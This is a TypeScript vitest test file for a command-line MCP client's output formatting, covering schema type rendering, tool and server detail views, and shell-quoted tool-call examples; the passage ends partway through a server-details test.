/**
 * Tests for CLI output formatting
 */

import type { MockInstance } from 'vitest';
import { execFileSync } from 'node:child_process';
import { extractAllTextContent } from '../../../src/cli/tool-result.js';

// Mock chalk to return plain strings (required because Jest can't handle chalk's ESM imports)
vi.mock('chalk', () => {
  const identity = (s: string): string => s;
  const hex = (): ((s: string) => string) => identity;
  const palette = {
    cyan: identity,
    yellow: identity,
    red: identity,
    dim: identity,
    gray: identity,
    bold: identity,
    green: identity,
    greenBright: identity,
    blue: identity,
    magenta: identity,
    white: identity,
    hex,
  };
  return { default: palette, ...palette };
});

// Mock sessions module before importing output
vi.mock('../../../src/lib/sessions.js', () => ({
  getSession: vi.fn().mockResolvedValue(null),
}));

// Import after mock is set up
import {
  formatSchemaType,
  shortType,
  formatToolParamsInline,
  formatSimplifiedArgs,
  formatTools,
  formatToolDetail,
  formatServerDetails,
  formatTask,
  formatTasks,
  formatCompletionResult,
  formatDiscoverResult,
  formatResources,
  formatResourceDetail,
  formatResourceContents,
  formatResourceTemplates,
  formatResourceTemplateDetail,
  formatPrompts,
  formatPromptDetail,
  formatSkills,
  formatSkillDetail,
  formatDirectoryChildren,
  formatSessionLine,
  formatHuman,
  formatOutput,
  logTarget,
  formatToolCallExample,
  formatToolHints,
  formatCallToolResultHuman,
  formatPath,
  quoteShellArg,
  formatConnectStatusBadge,
  rainbow,
} from '../../../src/cli/output.js';
import type {
  Tool,
  Resource,
  ResourceTemplate,
  Prompt,
  ServerDetails,
  SessionData,
  Skill,
} from '../../../src/lib/types.js';
import type { DecodedResourceContent } from '../../../src/lib/resource-content.js';

describe('rainbow', () => {
  it('returns empty string unchanged', () => {
    expect(rainbow('')).toBe('');
  });

  it('handles a single character without NaN (len-1 === 0 division)', () => {
    const result = rainbow('X');
    expect(result).toBe('X');
    expect(result).not.toContain('NaN');
  });

  it('handles a normal multi-character string', () => {
    const result = rainbow('Hi');
    expect(result).toBe('Hi');
  });
});

describe('extractAllTextContent', () => {
  it('should return text for single text content item', () => {
    const result = {
      content: [{ type: 'text', text: 'Hello world' }],
    };
    expect(extractAllTextContent(result)).toBe('Hello world');
  });

  it('should return text even if structuredContent is present', () => {
    const result = {
      content: [{ type: 'text', text: 'Some markdown' }],
      structuredContent: { foo: 'bar' },
    };
    expect(extractAllTextContent(result)).toBe('Some markdown');
  });

  it('should join texts when content is multiple text items', () => {
    const result = {
      content: [
        { type: 'text', text: 'First' },
        { type: 'text', text: 'Second' },
      ],
    };
    expect(extractAllTextContent(result)).toBe('First\nSecond');
  });

  it('should return undefined when content mixes text and non-text items', () => {
    const result = {
      content: [
        { type: 'text', text: 'First' },
        { type: 'image', data: 'base64...' },
      ],
    };
    expect(extractAllTextContent(result)).toBeUndefined();
  });

  it('should return undefined for non-text content type', () => {
    const result = {
      content: [{ type: 'image', data: 'base64...' }],
    };
    expect(extractAllTextContent(result)).toBeUndefined();
  });

  it('should return undefined for empty content array', () => {
    const result = {
      content: [],
    };
    expect(extractAllTextContent(result)).toBeUndefined();
  });

  it('should return undefined for missing content field', () => {
    const result = {
      structuredContent: { foo: 'bar' },
    };
    expect(extractAllTextContent(result)).toBeUndefined();
  });

  it('should return undefined for null', () => {
    expect(extractAllTextContent(null)).toBeUndefined();
  });

  it('should return undefined for undefined', () => {
    expect(extractAllTextContent(undefined)).toBeUndefined();
  });

  it('should return undefined for non-object', () => {
    expect(extractAllTextContent('string')).toBeUndefined();
    expect(extractAllTextContent(123)).toBeUndefined();
    expect(extractAllTextContent(true)).toBeUndefined();
  });

  it('should return undefined if text field is not a string', () => {
    const result = {
      content: [{ type: 'text', text: 123 }],
    };
    expect(extractAllTextContent(result)).toBeUndefined();
  });

  it('should handle empty string text', () => {
    const result = {
      content: [{ type: 'text', text: '' }],
    };
    expect(extractAllTextContent(result)).toBe('');
  });
});

describe('formatSchemaType', () => {
  it('should return simple type string', () => {
    expect(formatSchemaType({ type: 'string' })).toBe('string');
    expect(formatSchemaType({ type: 'number' })).toBe('number');
    expect(formatSchemaType({ type: 'boolean' })).toBe('boolean');
    expect(formatSchemaType({ type: 'integer' })).toBe('integer');
    expect(formatSchemaType({ type: 'object' })).toBe('object');
  });

  it('should handle union types (array of types)', () => {
    expect(formatSchemaType({ type: ['string', 'null'] })).toBe('string | null');
    expect(formatSchemaType({ type: ['number', 'string', 'boolean'] })).toBe(
      'number | string | boolean'
    );
  });

  it('should handle array type with items', () => {
    expect(formatSchemaType({ type: 'array', items: { type: 'string' } })).toBe('array<string>');
    expect(formatSchemaType({ type: 'array', items: { type: 'number' } })).toBe('array<number>');
    expect(
      formatSchemaType({
        type: 'array',
        items: { type: 'array', items: { type: 'boolean' } },
      })
    ).toBe('array<array<boolean>>');
  });

  it('should handle object type with properties', () => {
    expect(
      formatSchemaType({
        type: 'object',
        properties: { name: { type: 'string' } },
      })
    ).toBe('object');
  });

  it('should handle small enums (5 or fewer values)', () => {
    expect(formatSchemaType({ enum: ['a', 'b', 'c'] })).toBe('"a" | "b" | "c"');
    expect(formatSchemaType({ enum: [1, 2, 3] })).toBe('1 | 2 | 3');
    expect(formatSchemaType({ enum: [true, false] })).toBe('true | false');
  });

  it('should handle large enums (more than 5 values)', () => {
    expect(formatSchemaType({ enum: ['a', 'b', 'c', 'd', 'e', 'f'] })).toBe('enum(6 values)');
    expect(formatSchemaType({ enum: [1, 2, 3, 4, 5, 6, 7, 8, 9, 10] })).toBe('enum(10 values)');
  });

  it('should handle oneOf', () => {
    expect(formatSchemaType({ oneOf: [{ type: 'string' }, { type: 'number' }] })).toBe(
      'string | number'
    );
  });

  it('should handle anyOf', () => {
    expect(formatSchemaType({ anyOf: [{ type: 'boolean' }, { type: 'null' }] })).toBe(
      'boolean | null'
    );
  });

  it('should return "any" for invalid input', () => {
    expect(formatSchemaType(null as unknown as Record<string, unknown>)).toBe('any');
    expect(formatSchemaType(undefined as unknown as Record<string, unknown>)).toBe('any');
    expect(formatSchemaType('string' as unknown as Record<string, unknown>)).toBe('any');
    expect(formatSchemaType({} as Record<string, unknown>)).toBe('any');
  });
});

describe('shortType', () => {
  it('should abbreviate primitive types', () => {
    expect(shortType({ type: 'string' })).toBe('str');
    expect(shortType({ type: 'number' })).toBe('num');
    expect(shortType({ type: 'integer' })).toBe('int');
    expect(shortType({ type: 'boolean' })).toBe('bool');
    expect(shortType({ type: 'object' })).toBe('obj');
  });

  it('should format array types with brackets', () => {
    expect(shortType({ type: 'array', items: { type: 'string' } })).toBe('[str]');
    expect(shortType({ type: 'array', items: { type: 'number' } })).toBe('[num]');
    expect(shortType({ type: 'array', items: { type: 'object' } })).toBe('[obj]');
    expect(shortType({ type: 'array' })).toBe('[any]');
  });

  it('should handle nested arrays', () => {
    expect(shortType({ type: 'array', items: { type: 'array', items: { type: 'boolean' } } })).toBe(
      '[[bool]]'
    );
  });

  it('should handle union types, filtering null', () => {
    expect(shortType({ type: ['string', 'null'] })).toBe('str');
    expect(shortType({ type: ['number', 'string'] })).toBe('num | str');
  });

  it('should handle enums', () => {
    expect(shortType({ enum: ['a', 'b', 'c'] })).toBe('enum');
  });

  it('should return "any" for invalid input', () => {
    expect(shortType(null as unknown as Record<string, unknown>)).toBe('any');
    expect(shortType(undefined as unknown as Record<string, unknown>)).toBe('any');
    expect(shortType({} as Record<string, unknown>)).toBe('any');
  });
});

describe('formatToolParamsInline', () => {
  it('should return () for empty or missing properties', () => {
    expect(formatToolParamsInline({ type: 'object', properties: {} })).toBe('()');
    expect(formatToolParamsInline({ type: 'object' })).toBe('()');
    expect(formatToolParamsInline({})).toBe('()');
  });

  it('should show required params before optional params', () => {
    const schema = {
      type: 'object',
      properties: {
        optional1: { type: 'string' },
        required1: { type: 'number' },
      },
      required: ['required1'],
    };
    expect(formatToolParamsInline(schema)).toBe('(required1:num, optional1?:str)');
  });

  it('should truncate to 3 params with ellipsis', () => {
    const schema = {
      type: 'object',
      properties: {
        a: { type: 'string' },
        b: { type: 'string' },
        c: { type: 'string' },
        d: { type: 'string' },
      },
      required: ['a', 'b', 'c', 'd'],
    };
    expect(formatToolParamsInline(schema)).toBe('(a:str, b:str, c:str, \u2026)');
  });
});

describe('formatSimplifiedArgs', () => {
  it('should format simple properties with bullet points', () => {
    const schema = {
      type: 'object',
      properties: {
        name: { type: 'string' },
        age: { type: 'number' },
      },
    };
    const lines = formatSimplifiedArgs(schema);
    expect(lines).toHaveLength(2);
    expect(lines[0]).toBe('* `name`: string');
    expect(lines[1]).toBe('* `age`: number');
  });

  it('should mark required properties', () => {
    const schema = {
      type: 'object',
      properties: {
        name: { type: 'string' },
        email: { type: 'string' },
      },
      required: ['name'],
    };
    const lines = formatSimplifiedArgs(schema);
    expect(lines).toHaveLength(2);
    expect(lines[0]).toBe('* `name`: string [required]');
    expect(lines[1]).toBe('* `email`: string');
  });

  it('should include descriptions', () => {
    const schema = {
      type: 'object',
      properties: {
        path: { type: 'string', description: 'The file path to read' },
      },
    };
    const lines = formatSimplifiedArgs(schema);
    expect(lines).toHaveLength(1);
    expect(lines[0]).toBe('* `path`: string - The file path to read');
  });

  it('should include default values', () => {
    const schema = {
      type: 'object',
      properties: {
        limit: { type: 'number', default: 10 },
        enabled: { type: 'boolean', default: true },
        format: { type: 'string', default: 'json' },
      },
    };
    const lines = formatSimplifiedArgs(schema);
    expect(lines).toHaveLength(3);
    expect(lines[0]).toBe('* `limit`: number (default: 10)');
    expect(lines[1]).toBe('* `enabled`: boolean (default: true)');
    expect(lines[2]).toBe('* `format`: string (default: "json")');
  });

  it('should handle full combination of required, description, and default', () => {
    const schema = {
      type: 'object',
      properties: {
        query: {
          type: 'string',
          description: 'Search query',
        },
        limit: {
          type: 'number',
          description: 'Max results',
          default: 10,
        },
      },
      required: ['query'],
    };
    const lines = formatSimplifiedArgs(schema);
    expect(lines).toHaveLength(2);
    expect(lines[0]).toBe('* `query`: string [required] - Search query');
    expect(lines[1]).toBe('* `limit`: number (default: 10) - Max results');
  });

  it('should use custom indent', () => {
    const schema = {
      type: 'object',
      properties: {
        name: { type: 'string' },
      },
    };
    const lines = formatSimplifiedArgs(schema, '  ');
    expect(lines).toHaveLength(1);
    expect(lines[0]).toBe('  * `name`: string');
  });

  it('should return "(none)" for schema without properties', () => {
    const lines1 = formatSimplifiedArgs({ type: 'object' });
    expect(lines1).toEqual(['* (none)']);

    const lines2 = formatSimplifiedArgs({ type: 'object', properties: {} });
    expect(lines2).toEqual(['* (none)']);
  });

  it('should return "(none)" for null or invalid schema', () => {
    expect(formatSimplifiedArgs(null as unknown as Record<string, unknown>)).toEqual(['* (none)']);
    expect(formatSimplifiedArgs(undefined as unknown as Record<string, unknown>)).toEqual([
      '* (none)',
    ]);
    expect(formatSimplifiedArgs('string' as unknown as Record<string, unknown>)).toEqual([
      '* (none)',
    ]);
  });

  it('should handle complex types in properties', () => {
    const schema = {
      type: 'object',
      properties: {
        tags: { type: 'array', items: { type: 'string' } },
        status: { enum: ['active', 'inactive'] },
        data: { type: ['string', 'null'] },
      },
    };
    const lines = formatSimplifiedArgs(schema);
    expect(lines).toHaveLength(3);
    expect(lines[0]).toBe('* `tags`: array<string>');
    expect(lines[1]).toBe('* `status`: "active" | "inactive"');
    expect(lines[2]).toBe('* `data`: string | null');
  });
});

describe('formatTools', () => {
  const sampleTools: Tool[] = [
    {
      name: 'search_web',
      description: 'Search the web for information using DuckDuckGo and return relevant results',
      inputSchema: {
        type: 'object',
        properties: {
          query: { type: 'string', description: 'Search query' },
          maxResults: { type: 'number', description: 'Max results' },
          language: { type: 'string', description: 'Language code' },
        },
        required: ['query'],
      },
      outputSchema: {
        type: 'object',
        properties: {
          results: { type: 'array' },
          total: { type: 'number' },
        },
      },
      annotations: {
        readOnlyHint: true,
      },
    },
    {
      name: 'run_actor',
      description: 'Run an Apify Actor with the given input',
      inputSchema: {
        type: 'object',
        properties: {
          actorId: { type: 'string' },
          input: { type: 'object' },
          memory: { type: 'number' },
          timeout: { type: 'number' },
          build: { type: 'string' },
        },
        required: ['actorId'],
      },
      outputSchema: {
        type: 'array',
        items: {
          type: 'object',
          properties: {
            id: { type: 'string' },
            status: { type: 'string' },
          },
        },
      },
      annotations: {
        destructiveHint: true,
      },
    },
  ] as Tool[];

  describe('compact format (default)', () => {
    it('should show header with tool count', () => {
      const output = formatTools(sampleTools);
      expect(output).toContain('Tools (2):');
    });

    it('should show tool names in backticks', () => {
      const output = formatTools(sampleTools);
      expect(output).toContain('`search_web (');
      expect(output).toContain('`run_actor (');
    });

    it('should use * bullet character', () => {
      const output = formatTools(sampleTools);
      expect(output).toContain('* `');
    });

    it('should show inline parameters with short types after tool name', () => {
      const output = formatTools(sampleTools);
      // search_web: 1 required + 2 optional = 3 total, all shown
      expect(output).toContain('`search_web (query:str, maxResults?:num, language?:str)`');
      // run_actor: 1 required + 4 optional = 5 total, show first 3 + ellipsis
      expect(output).toContain('`run_actor (actorId:str, input?:obj, memory?:num, \u2026)`');
    });

    it('should show annotations after parameters', () => {
      const output = formatTools(sampleTools);
      expect(output).toContain('[read-only]');
      expect(output).toContain('[destructive]');
    });

    it('should show hint to fetch tool details before calling', () => {
      const output = formatTools(sampleTools);
      expect(output).toContain('Before calling a tool');
      expect(output).toContain('tools-get <name>');
      expect(output).toContain('tools-list --full');
    });

    it('should NOT show detailed input schema', () => {
      const output = formatTools(sampleTools);
      // Detailed format has "Input:" sections
      expect(output).not.toContain('Input:');
    });
  });

  describe('full format (with { full: true })', () => {
    it('should show detailed view with separators', () => {
      const output = formatTools(sampleTools, { full: true });
      expect(output).toContain('---');
    });

    it('should show Input sections', () => {
      const output = formatTools(sampleTools, { full: true });
      expect(output).toContain('Input:');
    });

    it('should show full parameter details with types', () => {
      const output = formatTools(sampleTools, { full: true });
      expect(output).toContain('`query`: string [required]');
      expect(output).toContain('`maxResults`: number');
    });

    it('should show full descriptions in code blocks', () => {
      const output = formatTools(sampleTools, { full: true });
      expect(output).toContain('Description:');
      expect(output).toContain('````');
      expect(output).toContain(
        'Search the web for information using DuckDuckGo and return relevant results'
      );
    });

    it('should NOT show hint about fetching tool details', () => {
      const output = formatTools(sampleTools, { full: true });
      expect(output).not.toContain('Before calling a tool');
    });
  });

  describe('edge cases', () => {
    it('should handle tools with no parameters', () => {
      const tools: Tool[] = [
        {
          name: 'no_params_tool',
          description: 'A tool with no parameters',
          inputSchema: { type: 'object', properties: {} },
        },
      ];

      const output = formatTools(tools);
      expect(output).toContain('`no_params_tool ()`');
    });

    it('should handle tools with no description', () => {
      const tools: Tool[] = [
        {
          name: 'undocumented',
          inputSchema: {
            type: 'object',
            properties: { arg: { type: 'string' } },
          },
        },
      ];

      const output = formatTools(tools);
      expect(output).toContain('`undocumented (arg?:str)`');
    });

    it('should handle empty tools array', () => {
      const output = formatTools([]);
      expect(output).toContain('Tools (0):');
    });

    it('should show task mode for tools with task support', () => {
      const tools = [
        {
          name: 'optional_tool',
          description: 'A tool with optional task support',
          inputSchema: { type: 'object', properties: {} },
          execution: { taskSupport: 'optional' },
        },
        {
          name: 'required_tool',
          description: 'A tool with required task support',
          inputSchema: { type: 'object', properties: {} },
          execution: { taskSupport: 'required' },
        },
        {
          name: 'forbidden_tool',
          description: 'A tool with forbidden task support',
          inputSchema: { type: 'object', properties: {} },
          execution: { taskSupport: 'forbidden' },
        },
        {
          name: 'sync_tool',
          description: 'A regular tool',
          inputSchema: { type: 'object', properties: {} },
        },
      ] as Tool[];

      const output = formatTools(tools);
      expect(output).toContain('`optional_tool ()` [task:optional]');
      expect(output).toContain('`required_tool ()` [task:required]');
      expect(output).not.toContain('`forbidden_tool ()` [');
      expect(output).not.toContain('`sync_tool ()` [');
    });

    it('should show all params when 3 or fewer total', () => {
      const tools: Tool[] = [
        {
          name: 'simple_tool',
          inputSchema: {
            type: 'object',
            properties: {
              a: { type: 'string' },
              b: { type: 'number' },
              c: { type: 'boolean' },
            },
            required: ['a'],
          },
        },
      ] as Tool[];

      const output = formatTools(tools);
      expect(output).toContain('`simple_tool (a:str, b?:num, c?:bool)`');
    });

    it('should show at most 3 params with ellipsis for the rest', () => {
      const tools: Tool[] = [
        {
          name: 'many_required',
          inputSchema: {
            type: 'object',
            properties: {
              a: { type: 'string' },
              b: { type: 'string' },
              c: { type: 'string' },
              d: { type: 'string' },
              e: { type: 'number' },
            },
            required: ['a', 'b', 'c', 'd'],
          },
        },
      ] as Tool[];

      const output = formatTools(tools);
      // Required params first, then optional; max 3 shown + ellipsis
      expect(output).toContain('`many_required (a:str, b:str, c:str, \u2026)`');
    });

    it('should combine annotations and task indicator', () => {
      const tools = [
        {
          name: 'combined_tool',
          inputSchema: { type: 'object', properties: {} },
          annotations: { readOnlyHint: true },
          execution: { taskSupport: 'required' },
        },
      ] as Tool[];

      const output = formatTools(tools);
      expect(output).toContain('[read-only, task:required]');
    });
  });
});

describe('formatToolDetail', () => {
  it('should format tool with all features: title, annotations, input, output, description', () => {
    const tool: Tool = {
      name: 'call-actor',
      description: 'Calls an Actor on Apify platform',
      inputSchema: {
        type: 'object',
        properties: {
          actorId: { type: 'string', description: 'Actor ID to call' },
          input: { type: 'object', description: 'Input for the Actor' },
        },
        required: ['actorId'],
      },
      outputSchema: {
        type: 'object',
        properties: {
          runId: { type: 'string', description: 'ID of the Actor run' },
        },
      },
      annotations: {
        title: 'Call Actor',
        openWorldHint: true,
      },
    };

    const output = formatToolDetail(tool);

    // Should contain title as heading
    expect(output).toContain('# Call Actor');

    // Should contain tool name with annotations
    expect(output).toContain('Tool:');
    expect(output).toContain('`call-actor`');
    expect(output).toContain('[open-world]');

    // Should contain Input section with arguments
    expect(output).toContain('Input:');
    expect(output).toContain('`actorId`');
    expect(output).toContain('[required]');
    expect(output).toContain('Actor ID to call');
    expect(output).toContain('`input`');

    // Should contain Output section
    expect(output).toContain('Output:');
    expect(output).toContain('`runId`');
    expect(output).toContain('ID of the Actor run');

    // Should contain Description in code block
    expect(output).toContain('Description:');
    expect(output).toContain('````');
    expect(output).toContain('Calls an Actor on Apify platform');
  });

  it('should format tool with minimal features (no title, no output, no annotations)', () => {
    const tool: Tool = {
      name: 'simple-tool',
      description: 'A simple tool',
      inputSchema: {
        type: 'object',
        properties: {
          query: { type: 'string' },
        },
      },
    };

    const output = formatToolDetail(tool);

    // Should NOT contain title heading (no annotations.title)
    expect(output).not.toContain('# ');

    // Should contain tool name
    expect(output).toContain('Tool:');
    expect(output).toContain('`simple-tool`');

    // Should NOT contain annotation brackets (no annotations)
    expect(output).not.toContain('[read-only]');
    expect(output).not.toContain('[open-world]');

    // Should contain Input section
    expect(output).toContain('Input:');
    expect(output).toContain('`query`');

    // Should NOT contain Output section
    expect(output).not.toMatch(/Output:/);

    // Should contain Description
    expect(output).toContain('Description:');
    expect(output).toContain('A simple tool');
  });

  it('should format tool with read-only annotation', () => {
    const tool: Tool = {
      name: 'fetch-data',
      description: 'Fetches data',
      inputSchema: {
        type: 'object',
        properties: {},
      },
      annotations: {
        readOnlyHint: true,
      },
    };

    const output = formatToolDetail(tool);

    expect(output).toContain('[read-only]');
    expect(output).not.toContain('[open-world]');
  });

  it('should show (none) for tool with no input properties', () => {
    const tool: Tool = {
      name: 'no-args-tool',
      description: 'Tool with no arguments',
      inputSchema: {
        type: 'object',
        properties: {},
      },
    };

    const output = formatToolDetail(tool);

    expect(output).toContain('Input:');
    expect(output).toContain('(none)');
  });

  it('should omit Description section when description is missing', () => {
    const tool: Tool = {
      name: 'undocumented-tool',
      inputSchema: {
        type: 'object',
        properties: {},
      },
    };

    const output = formatToolDetail(tool);

    // Description section should be omitted when no description
    expect(output).not.toContain('Description:');
  });

  it('should show default values for input arguments', () => {
    const tool: Tool = {
      name: 'tool-with-defaults',
      description: 'Tool with default values',
      inputSchema: {
        type: 'object',
        properties: {
          limit: { type: 'number', default: 100, description: 'Max items' },
          format: { type: 'string', default: 'json' },
        },
      },
    };

    const output = formatToolDetail(tool);

    expect(output).toContain('(default: 100)');
    expect(output).toContain('(default: "json")');
    // Default should come before description
    expect(output).toMatch(/\(default: 100\).*Max items/);
  });
});

describe('formatToolCallExample', () => {
  it('should show required params and fill optional up to 3', () => {
    const tool: Tool = {
      name: 'read_file',
      inputSchema: {
        type: 'object',
        properties: {
          path: { type: 'string' },
          encoding: { type: 'string', default: 'utf-8' },
          tail: { type: 'integer', minimum: 0 },
        },
        required: ['path'],
      },
    };

    const output = formatToolCallExample(tool, '@fs');
    expect(output).not.toBeNull();
    expect(output).toContain('tools-call read_file');
    expect(output).toContain('@fs');
    expect(output).toContain(`path:='"something"'`);
    expect(output).toContain(`encoding:='"utf-8"'`);
    expect(output).toContain('tail:=0');
  });

  it('should use default values when available', () => {
    const tool: Tool = {
      name: 'search',
      inputSchema: {
        type: 'object',
        properties: {
          query: { type: 'string' },
          limit: { type: 'number', default: 10 },
        },
        required: ['query'],
      },
    };

    const output = formatToolCallExample(tool, '@test');
    expect(output).toContain(`query:='"something"'`);
    expect(output).toContain('limit:=10');
  });

  it('should show example for tool with no parameters', () => {
    const tool: Tool = {
      name: 'ping',
      inputSchema: { type: 'object', properties: {} },
    };

    const output = formatToolCallExample(tool, '@srv');
    expect(output).not.toBeNull();
    expect(output).toContain('tools-call ping');
    // Should NOT contain any key:= pairs
    expect(output).not.toContain(':=');
  });

  it('should use enum first value as example', () => {
    const tool: Tool = {
      name: 'set-mode',
      inputSchema: {
        type: 'object',
        properties: {
          mode: { type: 'string', enum: ['fast', 'slow', 'normal'] },
        },
        required: ['mode'],
      },
    };

    const output = formatToolCallExample(tool, '@s');
    expect(output).toContain(`mode:='"fast"'`);
  });

  it('should use placeholder <@session> when no session name provided', () => {
    const tool: Tool = {
      name: 'test',
      inputSchema: { type: 'object', properties: { a: { type: 'string' } } },
    };

    const output = formatToolCallExample(tool);
    expect(output).toContain('<@session>');
  });

  it('should include --task for task:required tools', () => {
    const tool = {
      name: 'long-run',
      inputSchema: { type: 'object', properties: { q: { type: 'string' } }, required: ['q'] },
      execution: { taskSupport: 'required' },
    } as unknown as Tool;

    const output = formatToolCallExample(tool, '@s');
    expect(output).toContain('--task');
    expect(output).not.toContain('[--task]');
  });

  it('should include [--task] for task:optional tools', () => {
    const tool = {
      name: 'maybe-async',
      inputSchema: { type: 'object', properties: {} },
      execution: { taskSupport: 'optional' },
    } as unknown as Tool;

    const output = formatToolCallExample(tool, '@s');
    expect(output).toContain('[--task]');
  });

  it('should shell-quote array default values so they survive shell parsing', () => {
    // Regression: array defaults like ["markdown"] were being rendered without
    // shell quoting, so the shell stripped the inner double quotes and mcpc
    // received `[markdown]`, which is not valid JSON.
    const tool: Tool = {
      name: 'rag-web-browser',
      inputSchema: {
        type: 'object',
        properties: {
          query: { type: 'string' },
          outputFormats: { type: 'array', default: ['markdown'] },
        },
        required: ['query'],
      },
    };

    const output = formatToolCallExample(tool, '@apify');
    expect(output).toContain(`outputFormats:='["markdown"]'`);
  });

  it('should shell-quote object default values', () => {
    const tool: Tool = {
      name: 'configure',
      inputSchema: {
        type: 'object',
        properties: {
          config: { type: 'object', default: { key: 'value' } },
        },
        required: ['config'],
      },
    };

    const output = formatToolCallExample(tool, '@s');
    expect(output).toContain(`config:='{"key":"value"}'`);
  });

  it('should use an array or object example for array and object params without defaults', () => {
    const tool: Tool = {
      name: 'crawl',
      inputSchema: {
        type: 'object',
        properties: {
          urls: { type: 'array', items: { type: 'string' } },
          ids: { type: 'array' },
          options: { type: 'object' },
        },
        required: ['urls', 'ids', 'options'],
      },
    };

    const output = formatToolCallExample(tool, '@s');
    expect(output).toContain(`urls:='["something"]'`);
    expect(output).toContain(`ids:='[]'`);
    expect(output).toContain(`options:='{}'`);
  });

  it('should use an array or object example for nullable array and object params', () => {
    const tool: Tool = {
      name: 'crawl',
      inputSchema: {
        type: 'object',
        properties: {
          ids: { type: ['array', 'null'], items: { type: 'integer' } },
          options: { type: ['null', 'object'] },
          tags: { anyOf: [{ type: 'array', items: { type: 'string' } }, { type: 'null' }] },
        },
        required: ['ids', 'options', 'tags'],
      },
    };

    const output = formatToolCallExample(tool, '@s');
    expect(output).toContain(`ids:='[1]'`);
    expect(output).toContain(`options:='{}'`);
    expect(output).toContain(`tags:='["something"]'`);
  });

  it('should resolve $ref, tuple and required object properties in examples', () => {
    const tool: Tool = {
      name: 'plot',
      inputSchema: {
        type: 'object',
        $defs: {
          Point: {
            type: 'object',
            properties: { x: { type: 'number' }, label: { type: 'string' } },
            required: ['x'],
          },
        },
        properties: {
          points: { type: 'array', items: { $ref: '#/$defs/Point' } },
          range: {
            type: 'array',
            prefixItems: [{ type: 'integer', minimum: 0 }, { type: 'number' }],
          },
          mode: { const: 'fast' },
        },
        required: ['points', 'range', 'mode'],
      },
    };

    const output = formatToolCallExample(tool, '@s');
    expect(output).toContain(`points:='[{"x":1}]'`);
    expect(output).toContain(`range:='[0,1]'`);
    expect(output).toContain(`mode:='"fast"'`);
  });

  it('should stop following a recursive $ref', () => {
    const tool: Tool = {
      name: 'tree',
      inputSchema: {
        type: 'object',
        $defs: {
          Node: {
            type: 'object',
            properties: { child: { $ref: '#/$defs/Node' } },
            required: ['child'],
          },
        },
        properties: { root: { $ref: '#/$defs/Node' }, bad: { $ref: '#/$defs/%zz' } },
        required: ['root', 'bad'],
      },
    };

    const output = formatToolCallExample(tool, '@s');
    expect(output).toContain(`root:='{"child":{"child":{}}}'`);
    expect(output).toContain(`bad:='"something"'`);
  });
});

describe('formatToolHints', () => {
  it('should combine annotations and task support', () => {
    const tool = {
      name: 'test',
      inputSchema: { type: 'object', properties: {} },
      annotations: { destructiveHint: true, openWorldHint: true },
      execution: { taskSupport: 'required' },
    } as unknown as Tool;

    const hints = formatToolHints(tool);
    expect(hints).toContain('destructive');
    expect(hints).toContain('open-world');
    expect(hints).toContain('task:required');
  });

  it('should return null when no annotations and no task support', () => {
    const tool: Tool = {
      name: 'plain',
      inputSchema: { type: 'object', properties: {} },
    };

    expect(formatToolHints(tool)).toBeNull();
  });

  it('should show only task support when no annotations', () => {
    const tool = {
      name: 'async-only',
      inputSchema: { type: 'object', properties: {} },
      execution: { taskSupport: 'optional' },
    } as unknown as Tool;

    const hints = formatToolHints(tool);
    expect(hints).toBe('task:optional');
  });
});

describe('formatServerDetails', () => {
  it('should format server info with all features', () => {
    const details: ServerDetails = {
      protocolVersion: '2025-11-25',
      capabilities: {
        tools: { listChanged: true },
        resources: { subscribe: true, listChanged: true },
        prompts: { listChanged: false },
        logging: {},
        completions: {},
      },
      serverInfo: { name: 'Test Server', version: '1.2.3' },
      instructions: 'This is the server instructions.',
    };

    const output = formatServerDetails(details, '@test');

    // Should contain server info
    expect(output).toContain('Server:');
    expect(output).toContain('Test Server (version: 1.2.3)');

    // Should contain capabilities section
    expect(output).toContain('Capabilities:');
    expect(output).toContain('tools (dynamic)');
    expect(output).toContain('resources (supports subscribe, dynamic list)');
    expect(output).toContain('prompts');
    expect(output).toContain('logging');
    expect(output).toContain('completions');

    // Should contain available commands
    expect(output).toContain('Available commands:');
    expect(output).toContain('mcpc @test tools-list');
    expect(output).toContain('mcpc @test tools-call');
    expect(output).toContain('mcpc @test resources-list');
    expect(output).toContain('mcpc @test resources-read');
    expect(output).toContain('mcpc @test prompts-list');
    expect(output).toContain('mcpc @test completion-complete prompt|resource <ref> <arg1:=val1');
    expect(output).toContain('mcpc @test logging-set-level');

    // Should contain instructions in code block
    expect(output).toContain('Instructions:');
    expect(output).toContain('````');
    expect(output).toContain('This is the server instructions.');
  });

  it('shows the description and website URL a server advertises in serverInfo', () => {
    const details: ServerDetails = {
      protocolVersion: '2025-11-25',
      capabilities: { tools: {} },
      serverInfo: {
        name: 'Notion MCP',
        version: '1.2.0',
        description: "Notion's official MCP server.\nUse your workspace as a system of record.",
        websiteUrl: 'https://developers.notion.com/docs/mcp',
      },
    };

    const output = formatServerDetails(details, '@notion');

    expect(output).toContain('Notion MCP (version: 1.2.0)');
    expect(output).toContain(
      "* Description: Notion's official MCP server.\n               Use your workspace as a system of record."
    );
    expect(output).toContain('* Website: https://developers.notion.com/docs/mcp');
  });

  it('keeps the server line alone when no description or website URL is advertised', () => {
    const details: ServerDetails = {
      protocolVersion: '2025-11-25',
      capabilities: { tools: {} },
      serverInfo: { name: 'Bare Server', version: '1.0.0' },
    };

    const output = formatServerDetails(details, '@bare');

    expect(output).toContain('Server: Bare Server (version: 1.0.0)\n\nCapabilities:');
  });

  it('shows the MCP version with the transport and its connection mode', () => {
    const details: ServerDetails = {
      protocolVersion: '2026-07-28',
      capabilities: {},
      serverInfo: { name: 'Stateless Server', version: '1.0.0' },
      connectionMode: 'stateless',
      transport: 'streamable-http',
    };

    const output = formatServerDetails(details, '@s');

    expect(output).toContain('MCP: version 2026-07-28 / Streamable HTTP (stateless)');
  });

  it('keeps supportedVersions out of the human-mode version line (a --json-only detail)', () => {
    const details: ServerDetails = {
      protocolVersion: '2026-07-28',
      supportedVersions: ['2026-07-28', '2025-11-25'],
      capabilities: {},
      serverInfo: { name: 'Dual Server', version: '1.0.0' },
      connectionMode: 'stateless',
      transport: 'streamable-http',
    };

    const output = formatServerDetails(details, '@s');

    expect(output).toContain('MCP: version 2026-07-28 / Streamable HTTP (stateless)');
    expect(output).not.toContain('2025-11-25');
  });

  it('names the stdio transport', () => {
    const details: ServerDetails = {
      protocolVersion: '2025-11-25',
      capabilities: {},
      serverInfo: { name: 'Local Server', version: '1.0.0' },
      connectionMode: 'stateful',
      transport: 'stdio',
    };

    const output = formatServerDetails(details, '@s');

    expect(output).toContain('MCP: version 2025-11-25 / stdio (stateful)');
  });

  it('marks a pinned MCP version and omits an unknown connection mode', () => {
    const details: ServerDetails = {
      protocolVersion: '2025-11-25',
      capabilities: {},
